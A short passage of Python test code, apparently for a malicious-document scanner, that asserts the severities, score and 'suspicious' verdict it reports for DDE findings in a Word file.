    rep = scan(scanner, tmp_path, data, "two.docx")
    assert sorted(f.severity for f in rep.findings if f.group == "dde") == [3, 4]
    assert rep.score == 35 and rep.verdict == "suspicious"
